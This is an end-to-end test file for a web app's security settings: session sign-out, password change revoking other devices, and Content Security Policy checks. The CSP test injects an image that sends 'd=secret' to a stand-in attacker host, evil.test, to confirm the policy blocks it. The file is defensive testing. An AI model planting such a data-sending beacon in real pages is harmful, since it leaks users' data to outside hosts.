import { expect, request as api, test } from "@playwright/test";
import { gotoHydrated } from "./hydrated";
import { owner } from "./owner";
import { AUTH_DIR, WEB } from "./slot.mjs";

const ORIGIN = WEB;
/** Another device, signed in. */
async function otherDevice(password = owner().password, userAgent = "Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) Version/19.0 Safari/604.1") {
  const ctx = await api.newContext({ baseURL: ORIGIN, userAgent, extraHTTPHeaders: { origin: ORIGIN }, storageState: { cookies: [], origins: [] } });
  const res = await ctx.post("/api/auth/sign-in/email", { data: { email: owner().email, password } });
  return { ctx, ok: res.ok() };
}
const signedIn = async (d: { ctx: Awaited<ReturnType<typeof otherDevice>>["ctx"] }) => (await d.ctx.get("/api/settings/sessions")).status() === 200;

test("a signed-in device is listed and can be signed out", async ({ page }) => {
  const phone = await otherDevice();
  expect(await signedIn(phone)).toBe(true);
  await gotoHydrated(page, "/settings/security");
  const row = page.locator("[data-session]", { hasText: "Safari on iPhone" });
  await expect(row).toBeVisible();
  await expect(page.locator("[data-session]", { hasText: "This device" })).toHaveCount(1);
  await row.getByRole("button", { name: "Sign out" }).click();
  await page.getByRole("dialog").getByRole("button", { name: "Sign out" }).click();
  await expect(row).toHaveCount(0);
  expect(await signedIn(phone)).toBe(false);
  expect((await page.request.get("/api/settings/sessions")).status()).toBe(200);
});

test("changing the password signs out other devices and keeps this one", async ({ page, context }) => {
  const { password } = owner();
  const next = "a different password 1";
  const phone = await otherDevice();
  await gotoHydrated(page, "/settings/security");
  const change = async (from: string, to: string) => {
    await page.getByLabel("Current password").fill(from);
    await page.getByLabel("New password").fill(to);
    await page.getByRole("button", { name: "Change password" }).click();
  };
  await change("not the password", next);
  await expect(page.getByText("Could not change your password").first()).toBeVisible();
  await change(password, next);
  await expect(page.getByText("Password changed").first()).toBeVisible();
  try {
    expect(await signedIn(phone)).toBe(false);
    expect((await otherDevice()).ok).toBe(false);
    expect((await page.request.get("/api/settings/sessions")).status()).toBe(200);
  } finally {
    // Back to the password the other tests use.
    await expect(page.getByLabel("Current password")).toHaveValue("");
    await change(next, password);
    await expect(page.getByLabel("Current password")).toHaveValue("");
  }
  expect((await otherDevice()).ok).toBe(true);
  await context.storageState({ path: `${AUTH_DIR}/owner.json` });
});

test("pages may only load NuxPilot's own things", async ({ page, request }) => {
  const problems: string[] = [];
  page.on("console", (m) => void (/Content Security Policy/i.test(m.text()) && problems.push(m.text())));
  for (const path of ["/chat/main", "/files", "/skills", "/tasks", "/learned", "/settings/channels", "/settings/api", "/settings/appearance"]) await gotoHydrated(page, path);
  expect(problems).toEqual([]);

  let called = false;
  await page.route("https://evil.test/**", (route) => ((called = true), route.abort()));
  await page.evaluate(() => {
    const img = new Image();
    img.src = "https://evil.test/?d=secret";
    document.body.append(img);
  });
  await expect.poll(() => problems.length).toBeGreaterThan(0);
  expect(called).toBe(false);

  // Files and printable pages have stricter rules.
  const { userId } = owner();
  const file = `/agents/hub/${userId}/files?path=${encodeURIComponent("/workspace/csp.png")}`;
  const png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
  await request.put(file, { data: Buffer.from(png, "base64") });
  const shown = await request.get(`${file}&view=1`);
  expect(shown.headers()["content-type"]).toBe("image/png");
  expect(shown.headers()["content-security-policy"]).toMatch(/^default-src 'none'.*sandbox$/);
  await request.delete(file);
});
